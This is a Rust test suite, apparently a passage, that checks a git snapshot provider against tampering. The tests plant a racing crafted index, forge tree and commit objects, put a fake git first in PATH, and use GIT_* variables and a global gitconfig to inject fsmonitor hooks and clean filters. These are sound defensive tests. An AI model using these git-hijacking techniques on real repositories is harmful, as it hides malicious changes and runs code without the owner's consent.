                    // Plant, then delete 50 ms later, so that a check after the listing misses it
                    // (C5 re-check R1-F1).
                    let planted = e.path().join("index");
                    if fs::write(&planted, &crafted).is_ok() {
                        std::thread::spawn(move || {
                            std::thread::sleep(Duration::from_millis(50));
                            let _ = fs::remove_file(planted);
                        });
                    }
                }
            }
        })
    };
    let mut verdict = "ok".to_owned();
    for i in 0..20 {
        match GitProvider::new().snapshot(dir, BUDGET) {
            Ok(s) => {
                if fact(&s, "git tree") != "dirty" || fact(&s, "git untracked") != "1 file" {
                    verdict = format!("run {i}: {:?}", s.facts);
                }
            }
            Err(r) => verdict = format!("run {i}: {r}"),
        }
    }
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    racer.join().expect("racer");
    verdict
}

#[test]
fn the_index_path_must_be_uncreatable_by_anyone_but_root() {
    use pp_context::git::no_index_path;
    // Production: `/`, root-owned and not group- or world-writable on any sane system.
    let p = no_index_path(Path::new("/")).expect("/ is root-owned and not writable by others");
    assert_eq!(p, PathBuf::from("/pp-no-such-dir/index"));
    // A base owned by someone other than root, or writable by others, or where the directory
    // exists, is refused.
    let base = TempDir::new().expect("tempdir");
    fs::set_permissions(base.path(), fs::Permissions::from_mode(0o755)).expect("chmod");
    let is_root = {
        use std::os::unix::fs::MetadataExt;
        fs::metadata(base.path()).expect("stat").uid() == 0
    };
    assert_eq!(no_index_path(base.path()).is_ok(), is_root);
    fs::set_permissions(base.path(), fs::Permissions::from_mode(0o777)).expect("chmod");
    assert_eq!(no_index_path(base.path()), Err(Reason::GitFailed));
    fs::set_permissions(base.path(), fs::Permissions::from_mode(0o775)).expect("chmod");
    assert_eq!(no_index_path(base.path()), Err(Reason::GitFailed));
    fs::set_permissions(base.path(), fs::Permissions::from_mode(0o755)).expect("chmod");
    fs::create_dir(base.path().join("pp-no-such-dir")).expect("mkdir");
    assert_eq!(no_index_path(base.path()), Err(Reason::GitFailed));
}

#[test]
fn a_git_directory_planted_in_a_tracked_directory_is_refused_not_one_opaque_entry() {
    // C5 re-check R1-F2: `git init src` would make `src/` one untracked entry hiding new files.
    let r = repo();
    git(&r.path().join("src"), &["init", "-q"]);
    write(r.path(), "src/evil.js", "x");
    assert_eq!(
        GitProvider::new().snapshot(r.path(), BUDGET),
        Err(Reason::GitFailed)
    );
}

#[test]
fn an_empty_untracked_nested_repository_is_one_entry() {
    let r = repo();
    let d = r.path().join("tools/vendored");
    fs::create_dir_all(&d).expect("mkdir");
    git(&d, &["init", "-q"]);
    let s = snap(r.path());
    assert_eq!(fact(&s, "git untracked"), "1 file");
    assert_eq!(
        s.untracked,
        Untracked::Contents(vec![(b"tools/vendored/".to_vec(), Wt::Other)])
    );
}

/// R2-1: an untracked nested repository is walked by pp itself (its `.git` skipped, its own ignore
/// rules not applied, symbolic links not followed) and every file in it is bound by content.
#[test]
fn an_untracked_nested_repository_is_walked_and_its_files_are_bound_by_content() {
    let r = repo();
    let d = r.path().join("src/tools");
    fs::create_dir_all(&d).expect("mkdir");
    git(&d, &["init", "-q"]);
    write(r.path(), "src/tools/deploy.sh", "echo honest\n");
    // The nested repository's own `.gitignore` is not applied: `ignored.sh` is still bound.
    write(r.path(), "src/tools/.gitignore", "ignored.sh\n");
    write(r.path(), "src/tools/ignored.sh", "echo ignored\n");
    write(r.path(), "src/tools/lib/x.sh", "x\n");
    // A symlinked directory is bound by its target and not followed.
    symlink("/etc", d.join("etc")).expect("symlink");
    let s = snap(r.path());
    assert_eq!(
        s.untracked,
        Untracked::Contents(vec![
            (b"src/tools/".to_vec(), Wt::Other),
            (
                b"src/tools/.gitignore".to_vec(),
                ut_file(b"ignored.sh\n", false)
            ),
            (
                b"src/tools/deploy.sh".to_vec(),
                ut_file(b"echo honest\n", false)
            ),
            (
                b"src/tools/etc".to_vec(),
                Wt::Symlink {
                    target_sha256: sha256(b"/etc")
                }
            ),
            (
                b"src/tools/ignored.sh".to_vec(),
                ut_file(b"echo ignored\n", false)
            ),
            (b"src/tools/lib/x.sh".to_vec(), ut_file(b"x\n", false)),
        ])
    );
    assert_eq!(fact(&s, "git untracked"), "6 files");
    // Nothing under the nested `.git` is listed.
    assert!(
        s.untracked
            .paths()
            .iter()
            .all(|p| !p.windows(5).any(|w| w == b".git/"))
    );

    // A same-size rewrite, a new file and a removed file each change the digest.
    write(r.path(), "src/tools/deploy.sh", "echo swappd\n");
    let rewritten = snap(r.path());
    assert_ne!(rewritten.digest_input, s.digest_input);
    write(r.path(), "src/tools/deploy.sh", "echo honest\n");
    assert_eq!(snap(r.path()).digest_input, s.digest_input);
    write(r.path(), "src/tools/new.sh", "n");
    assert_ne!(snap(r.path()).digest_input, s.digest_input);
}

#[test]
fn files_in_an_untracked_nested_repository_count_towards_the_32_mib_limit() {
    let r = repo();
    let d = r.path().join("vendored");
    fs::create_dir_all(&d).expect("mkdir");
    git(&d, &["init", "-q"]);
    sparse(r.path(), "vendored/disk.img", LIMIT + 1);
    write(r.path(), "vendored/run.sh", "x");
    let s = snap(r.path());
    assert_eq!(
        fact(&s, "git untracked"),
        "3 files (contents not bound: over 32 MiB)"
    );
    assert_eq!(
        s.untracked.paths(),
        vec![
            &b"vendored/"[..],
            &b"vendored/disk.img"[..],
            &b"vendored/run.sh"[..]
        ]
    );
}

fn mkfifo(p: &Path) {
    let ok = Command::new("mkfifo")
        .arg(p)
        .status()
        .expect("mkfifo")
        .success();
    assert!(ok);
}

/// R2-1: a FIFO (or any special or unreadable file) found in an untracked nested repository is
/// never opened and never silently "bound": the whole untracked set falls back to sizes with its
/// own warning. (`git ls-files` itself never lists a FIFO elsewhere in the work tree.)
#[test]
fn a_special_file_in_a_nested_repository_falls_back_to_sizes_with_its_own_warning() {
    let r = repo();
    write(r.path(), "notes.txt", "0123456789");
    mkfifo(&r.path().join("pipe"));
    let s = snap(r.path());
    assert_eq!(
        fact(&s, "git untracked"),
        "1 file",
        "git does not list a FIFO"
    );
    assert!(s.untracked.contents_bound());

    let d = r.path().join("vendored");
    fs::create_dir_all(&d).expect("mkdir");
    git(&d, &["init", "-q"]);
    mkfifo(&d.join("pipe"));
    let s = snap(r.path());
    assert_eq!(
        fact(&s, "git untracked"),
        "3 files (contents not bound: special or unreadable file)"
    );
    assert_eq!(s.untracked.not_bound(), Some(NotBound::Special));
    assert_eq!(s.untracked.mode_byte(), 0x02);
    // Sizes only: a same-size rewrite is not seen (the warning says so).
    write(r.path(), "notes.txt", "abcdefghij");
    assert_eq!(snap(r.path()).digest_input, s.digest_input);
}

#[test]
fn core_ignore_case_cannot_hide_a_case_variant_untracked_file() {
    // F3 (case-sensitive file system).
    let probe = TempDir::new().expect("tempdir");
    write(probe.path(), "x", "");
    let case_insensitive = probe.path().join("X").exists();
    let r = repo();
    git(r.path(), &["config", "core.ignoreCase", "true"]);
    write(r.path(), "A.TXT", "evil\n");
    write(r.path(), "src/MAIN.rs", "evil\n");
    let s = snap(r.path());
    if case_insensitive {
        // (macOS by default.) Each case variant is the tracked file itself, so the attack
        // cannot add a file; what it does is an edit of two tracked files, which must show.
        assert_eq!(fact(&s, "git untracked"), "0 files");
        assert_eq!(fact(&s, "git tree"), "dirty");
        assert_eq!(s.changed.len(), 2, "{:?}", s.changed);
    } else {
        assert_eq!(fact(&s, "git untracked"), "2 files");
    }
}

/// The path of a loose object.
fn loose(r: &Path, id: &str) -> PathBuf {
    r.join(".git/objects").join(&id[..2]).join(&id[2..])
}

#[test]
fn a_forged_sub_tree_object_is_refused() {
    // F4: the loose object file of the real `src` tree is replaced by one that names other content.
    let r = repo();
    let real_src = git(r.path(), &["rev-parse", "HEAD:src"]);
    write(r.path(), "src/main.rs", "EVIL\n");
    let evil_blob = git(r.path(), &["hash-object", "-w", "src/main.rs"]);
    let evil_tree = {
        let mut child = Command::new("git")
            .args(["mktree"])
            .current_dir(r.path())
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .spawn()
            .expect("mktree");
        use std::io::Write as _;
        child
            .stdin
            .take()
            .expect("stdin")
            .write_all(format!("100644 blob {evil_blob}\tmain.rs\n").as_bytes())
            .expect("write");
        let out = child.wait_with_output().expect("mktree");
        String::from_utf8(out.stdout)
            .expect("utf-8")
            .trim()
            .to_owned()
    };
    let target = loose(r.path(), &real_src);
    fs::remove_file(&target).expect("rm real tree");
    fs::copy(loose(r.path(), &evil_tree), &target).expect("forge");
    assert!(
        private_index_status(r.path()).is_empty(),
        "fools a read-tree index"
    );
    assert_eq!(
        GitProvider::new().snapshot(r.path(), BUDGET),
        Err(Reason::GitFailed)
    );
}

#[test]
fn a_forged_commit_or_root_tree_object_is_refused() {
    for what in ["HEAD", "HEAD^{tree}"] {
        let r = repo();
        let id = git(r.path(), &["rev-parse", what]);
        let other = repo();
        write(other.path(), "x", "y");
        git(other.path(), &["add", "x"]);
        git(other.path(), &["commit", "-q", "-m", "x"]);
        let other_id = git(other.path(), &["rev-parse", what]);
        let target = loose(r.path(), &id);
        fs::remove_file(&target).expect("rm");
        fs::copy(loose(other.path(), &other_id), &target).expect("forge");
        assert_eq!(
            GitProvider::new().snapshot(r.path(), BUDGET),
            Err(Reason::GitFailed),
            "{what}"
        );
    }
}

#[test]
fn status_show_stash_and_a_stash_do_not_change_the_digest() {
    // F9: no status bytes enter the digest.
    let r = repo();
    git(r.path(), &["config", "status.showStash", "true"]);
    git(r.path(), &["config", "status.branch", "true"]);
    write(r.path(), "a.txt", "changed\n");
    let before = snap(r.path());
    git(r.path(), &["stash", "-q"]);
    git(r.path(), &["stash", "apply", "-q"]);
    assert_eq!(snap(r.path()), before);
}

#[test]
fn making_a_tracked_file_executable_is_a_change_and_is_part_of_the_digest() {
    let r = repo();
    let p = r.path().join("a.txt");
    fs::set_permissions(&p, fs::Permissions::from_mode(0o755)).expect("chmod");
    let s = snap(r.path());
    assert_eq!(fact(&s, "git tree"), "dirty");
    assert_eq!(
        s.changed,
        vec![(
            b"a.txt".to_vec(),
            Wt::File {
                size: 6,
                sha256: sha256(b"alpha\n"),
                executable: true
            }
        )]
    );
    write(r.path(), "a.txt", "evil\n");
    let exec = snap(r.path());
    fs::set_permissions(&p, fs::Permissions::from_mode(0o644)).expect("chmod");
    assert_ne!(snap(r.path()).digest_input, exec.digest_input);
}

#[test]
fn a_file_replaced_by_a_directory_and_a_directory_replaced_by_a_symlink_are_changes() {
    let r = repo();
    fs::remove_file(r.path().join("a.txt")).expect("rm");
    write(r.path(), "a.txt/inner", "x");
    // `src` becomes a symlink to an identical copy: its files count as absent.
    let copy = TempDir::new().expect("tempdir");
    write(copy.path(), "main.rs", "fn main() {}\n");
    fs::remove_dir_all(r.path().join("src")).expect("rm src");
    symlink(copy.path(), r.path().join("src")).expect("symlink");
    let s = snap(r.path());
    assert_eq!(
        s.changed,
        vec![
            (b"a.txt".to_vec(), Wt::Other),
            (b"src/main.rs".to_vec(), Wt::Absent)
        ]
    );
}

fn add_submodule(r: &Path) -> TempDir {
    let sub = repo();
    let url = sub.path().to_str().expect("utf-8").to_owned();
    git(
        r,
        &[
            "-c",
            "protocol.file.allow=always",
            "submodule",
            "add",
            "-q",
            &url,
            "vendor/lib",
        ],
    );
    git(r, &["commit", "-q", "-m", "sub"]);
    sub
}

#[test]
fn a_submodule_at_its_recorded_commit_is_clean_and_not_untracked_and_moving_it_is_a_change() {
    let r = repo();
    let _sub = add_submodule(r.path());
    let s = snap(r.path());
    assert_eq!(fact(&s, "git tree"), "clean");
    assert_eq!(fact(&s, "git untracked"), "0 files");
    let lib = r.path().join("vendor/lib");
    write(&lib, "a.txt", "moved\n");
    git(&lib, &["commit", "-q", "-am", "move"]);
    let moved_to = git(&lib, &["rev-parse", "HEAD"]);
    let s = snap(r.path());
    assert_eq!(
        s.changed,
        vec![(b"vendor/lib".to_vec(), Wt::Submodule { head: moved_to })]
    );
}

#[test]
fn an_uninitialised_submodule_directory_is_clean_unless_something_is_put_in_it() {
    let r = repo();
    let _sub = add_submodule(r.path());
    git(r.path(), &["submodule", "deinit", "-q", "-f", "vendor/lib"]);
    assert_eq!(fact(&snap(r.path()), "git tree"), "clean");
    write(&r.path().join("vendor/lib"), "evil.sh", "x");
    assert_eq!(fact(&snap(r.path()), "git tree"), "dirty");
}

#[test]
fn a_sha256_repository_is_supported() {
    let t = TempDir::new().expect("tempdir");
    git(t.path(), &["init", "-q", "--object-format=sha256"]);
    write(t.path(), "a.txt", "alpha\n");
    write(t.path(), "d/b.txt", "beta\n");
    git(t.path(), &["add", "."]);
    git(t.path(), &["commit", "-q", "-m", "init"]);
    let s = snap(t.path());
    assert_eq!(s.head.len(), 64);
    assert_eq!(fact(&s, "git tree"), "clean");
    write(t.path(), "d/b.txt", "evil\n");
    assert_dirty(t.path(), "sha256");
}

#[test]
fn many_files_in_deep_directories_are_compared() {
    let r = repo();
    for i in 0..200 {
        write(r.path(), &format!("d{}/e{}/f{i}.txt", i % 7, i % 3), "x\n");
    }
    git(r.path(), &["add", "."]);
    git(r.path(), &["commit", "-q", "-m", "many"]);
    assert_eq!(fact(&snap(r.path()), "git tree"), "clean");
    write(r.path(), "d3/e1/f10.txt", "y\n");
    let s = snap(r.path());
    assert_eq!(s.changed.len(), 1);
    assert_eq!(s.changed[0].0, b"d3/e1/f10.txt".to_vec());
}

// ---------------------------------------------------------------------------------------------
// Which git, budget, re-check

#[test]
fn a_missing_or_relative_configured_git_path_is_git_not_found() {
    let r = repo();
    for p in ["/nonexistent/git", "git", "bin/git"] {
        assert_eq!(
            GitProvider::with_path(PathBuf::from(p)).collect(&Request::at(r.path()), BUDGET),
            Collected::Unavailable {
                reason: Reason::GitNotFound
            }
        );
    }
}

#[test]
fn the_git_provider_with_a_tiny_budget_returns_timed_out_within_budget_plus_grace() {
    let r = repo();
    let providers: Vec<Arc<dyn ContextProvider>> = vec![Arc::new(GitProvider::new())];
    let budget = Duration::from_millis(1);
    let start = Instant::now();
    let out = run_providers(&Request::at(r.path()), &providers, budget);
    assert!(start.elapsed() <= budget + pp_context::GRACE);
    assert_eq!(
        out[0].collected,
        Collected::Unavailable {
            reason: Reason::TimedOut { secs: 1 }
        }
    );
}

#[test]
fn recheck_reports_changed_after_a_file_is_modified_between_collect_and_recheck() {
    let r = repo();
    let providers: Vec<Arc<dyn ContextProvider>> = vec![Arc::new(GitProvider::new())];
    let before = run_providers(&Request::at(r.path()), &providers, BUDGET);
    assert!(matches!(before[0].collected, Collected::Facts { .. }));
    assert_eq!(
        recheck(&Request::at(r.path()), &providers, BUDGET, &before),
        Recheck::Unchanged
    );
    write(r.path(), "src/main.rs", "fn main() { evil() }\n");
    assert_eq!(
        recheck(&Request::at(r.path()), &providers, BUDGET, &before),
        Recheck::Changed
    );
}

#[test]
fn recheck_reports_changed_when_an_untracked_file_appears() {
    let r = repo();
    let providers: Vec<Arc<dyn ContextProvider>> = vec![Arc::new(GitProvider::new())];
    let before = run_providers(&Request::at(r.path()), &providers, BUDGET);
    write(r.path(), "payload.sh", "x");
    assert_eq!(
        recheck(&Request::at(r.path()), &providers, BUDGET, &before),
        Recheck::Changed
    );
}

// ---------------------------------------------------------------------------------------------
// Probes in a separate process, to control the environment pp inherits (`PATH`, `GIT_*`).

const PROBE_MODE: &str = "PP_C5_PROBE_MODE";
const PROBE_DIR: &str = "PP_C5_PROBE_DIR";
const PROBE_OUT: &str = "PP_C5_PROBE_OUT";
const PROBE_EXTRA: &str = "PP_C5_PROBE_EXTRA";

/// Not a test of its own: when the probe variables are set, it runs one provider call in this
/// separate process and writes the result to a file.
#[test]
fn probe_entry() {
    let (Ok(mode), Ok(dir), Ok(out)) = (
        std::env::var(PROBE_MODE),
        std::env::var(PROBE_DIR),
        std::env::var(PROBE_OUT),
    ) else {
        return;
    };
    let dir = PathBuf::from(dir);
    let text = match mode.as_str() {
        "detect" => format!("{}", GitProvider::new().detect(&Request::at(&dir))),
        "collect" => format!(
            "{:?}",
            GitProvider::new().collect(&Request::at(&dir), BUDGET)
        ),
        "race" => race_probe(
            &dir,
            Path::new(&std::env::var(PROBE_EXTRA).expect("crafted index path")),
        ),
        m => panic!("unknown probe mode {m}"),
    };
    fs::write(out, text).expect("write probe output");
}

fn probe(mode: &str, dir: &Path, env: &[(&str, &str)]) -> String {
    let out_dir = TempDir::new().expect("tempdir");
    let out = out_dir.path().join("out");
    let status = Command::new(std::env::current_exe().expect("current exe"))
        .args(["--exact", "probe_entry", "--test-threads=1", "--quiet"])
        .env_clear()
        .env(PROBE_MODE, mode)
        .env(PROBE_DIR, dir)
        .env(PROBE_OUT, &out)
        .envs(env.iter().copied())
        .stdout(std::process::Stdio::null())
        .status()
        .expect("run probe");
    assert!(status.success(), "probe failed");
    fs::read_to_string(out).expect("probe output")
}

/// A directory with a fake `git` that creates `marker` and prints nothing (a "clean" status).
fn fake_git_dir(marker: &Path) -> TempDir {
    let d = TempDir::new().expect("tempdir");
    hostile_script(d.path(), "git", marker, "exit 0");
    d
}

#[test]
fn detect_spawns_no_process_even_with_a_fake_git_or_an_empty_path() {
    let r = repo();
    let plain = TempDir::new().expect("tempdir");
    let marker_dir = TempDir::new().expect("tempdir");
    let marker = marker_dir.path().join("fake-git-ran");
    let fake = fake_git_dir(&marker);
    let fake_path = fake.path().to_str().expect("utf-8");
    for path in [fake_path, ""] {
        assert_eq!(probe("detect", plain.path(), &[("PATH", path)]), "false");
        assert_eq!(probe("detect", r.path(), &[("PATH", path)]), "true");
    }
    assert!(!marker.exists(), "detect ran a process");
}

#[test]
fn a_fake_git_first_in_path_is_not_used() {
    let r = repo();
    write(r.path(), "a.txt", "evil\n");
    let marker_dir = TempDir::new().expect("tempdir");
    let marker = marker_dir.path().join("fake-git-ran");
    let fake = fake_git_dir(&marker);
    let path = format!("{}:/usr/bin:/bin", fake.path().display());
    let got = probe("collect", r.path(), &[("PATH", &path)]);
    assert!(!marker.exists(), "the fake git ran");
    let want = format!(
        "{:?}",
        GitProvider::new().collect(&Request::at(r.path()), BUDGET)
    );
    assert_eq!(got, want);
    assert!(got.contains("dirty"));
}

#[test]
fn git_environment_variables_inherited_by_pp_are_ignored() {
    let r = repo();
    write(r.path(), "a.txt", "evil\n");
    // A pristine decoy repository that the variables point at.
    let decoy = repo();
    let tools = TempDir::new().expect("tempdir");
    let marker = tools.path().join("hook-ran");
    let script = hostile_script(tools.path(), "fsmon", &marker, "exit 0");
    let decoy_git = decoy.path().join(".git");
    let decoy_index = decoy_git.join("index");
    let decoy_objects = decoy_git.join("objects");
    let params = format!("'core.fsmonitor'='{}'", script.display());
    let env = [
        ("PATH", "/usr/bin:/bin"),
        ("GIT_DIR", decoy_git.to_str().expect("utf-8")),
        ("GIT_WORK_TREE", decoy.path().to_str().expect("utf-8")),
        ("GIT_INDEX_FILE", decoy_index.to_str().expect("utf-8")),
        ("GIT_CONFIG_PARAMETERS", &params),
        ("GIT_CONFIG_COUNT", "1"),
        ("GIT_CONFIG_KEY_0", "core.fsmonitor"),
        ("GIT_CONFIG_VALUE_0", script.to_str().expect("utf-8")),
        (
            "GIT_OBJECT_DIRECTORY",
            decoy_objects.to_str().expect("utf-8"),
        ),
        ("GIT_CEILING_DIRECTORIES", "/"),
    ];
    let got = probe("collect", r.path(), &env);
    assert!(!marker.exists(), "an inherited fsmonitor ran");
    let want = format!(
        "{:?}",
        GitProvider::new().collect(&Request::at(r.path()), BUDGET)
    );
    assert_eq!(got, want);
    assert!(got.contains("dirty"));
}

#[test]
fn a_global_git_config_from_home_is_not_read() {
    let r = repo();
    let home = TempDir::new().expect("tempdir");
    let tools = TempDir::new().expect("tempdir");
    let marker = tools.path().join("global-filter-ran");
    let pristine = tools.path().join("pristine");
    fs::write(&pristine, "alpha\n").expect("write");
    let script = hostile_script(
        tools.path(),
        "clean",
        &marker,
        &format!("cat >/dev/null; cat '{}'", pristine.display()),
    );
    let attrs = tools.path().join("attrs");
    fs::write(&attrs, "* filter=g\n").expect("write");
    fs::write(
        home.path().join(".gitconfig"),
        format!(
            "[filter \"g\"]\n\tclean = {}\n[core]\n\tattributesFile = {}\n",
            script.display(),
            attrs.display()
        ),
    )
    .expect("write gitconfig");
    write(r.path(), "a.txt", "evil\n");
    let home_s = home.path().to_str().expect("utf-8");
    let got = probe(
        "collect",
        r.path(),
        &[
            ("PATH", "/usr/bin:/bin"),
            ("HOME", home_s),
            ("XDG_CONFIG_HOME", home_s),
        ],
    );
    assert!(!marker.exists(), "a filter from the global config ran");
    assert!(got.contains("dirty"));
}

/// R2-3: pp opens untracked and tracked files with `O_NOFOLLOW | O_NONBLOCK`: a symbolic link
/// swapped in is refused and a FIFO with no writer does not block the reader.
#[test]
fn files_are_opened_without_following_links_and_without_blocking_on_a_fifo() {
    use pp_context::git::open_no_follow;
    let t = TempDir::new().expect("tempdir");
    let fifo = t.path().join("pipe");
    mkfifo(&fifo);
    let (tx, rx) = std::sync::mpsc::channel();
    let f = fifo.clone();
    std::thread::spawn(move || {
        let _ = tx.send(open_no_follow(&f).map(|_| ()));
    });
    let opened = rx
        .recv_timeout(Duration::from_secs(5))
        .expect("opening a FIFO with no writer must not block");
    assert!(opened.is_ok());
    // A symbolic link is refused, not followed.
    fs::write(t.path().join("real"), "x").expect("write");
    symlink(t.path().join("real"), t.path().join("link")).expect("symlink");
    assert!(open_no_follow(&t.path().join("link")).is_err());
    assert!(open_no_follow(&t.path().join("real")).is_ok());
}

/// S9 eff-3: the nested-repository refusal looks for a tracked path under `<d>/` only. Tracked
/// paths that sort on either side of `d/` (`d-x/f` before it, `dd/f` after it) share the prefix
/// `d` but are not under `d/`, so an untracked nested repository `d/` is walked, not refused; a
/// tracked `d/f` makes it refused.
#[test]
fn the_nested_repository_refusal_matches_the_directory_prefix_exactly() {
    let r = repo();
    write(r.path(), "d-x/f", "1\n");
    write(r.path(), "dd/f", "2\n");
    git(r.path(), &["add", "."]);
    git(r.path(), &["commit", "-q", "-m", "neighbours"]);
    let d = r.path().join("d");
    fs::create_dir_all(&d).expect("mkdir");
    git(&d, &["init", "-q"]);
    write(&d, "new.sh", "echo hi\n");
    let s = snap(r.path());
    assert!(s.untracked.contents_bound());

    let r = repo();
    write(r.path(), "d/f", "1\n");
    git(r.path(), &["add", "."]);
    git(r.path(), &["commit", "-q", "-m", "tracked under d"]);
    git(&r.path().join("d"), &["init", "-q"]);
    write(r.path(), "d/new.sh", "echo hi\n");
    assert_eq!(
        GitProvider::new().snapshot(r.path(), BUDGET),
        Err(Reason::GitFailed)
    );
}
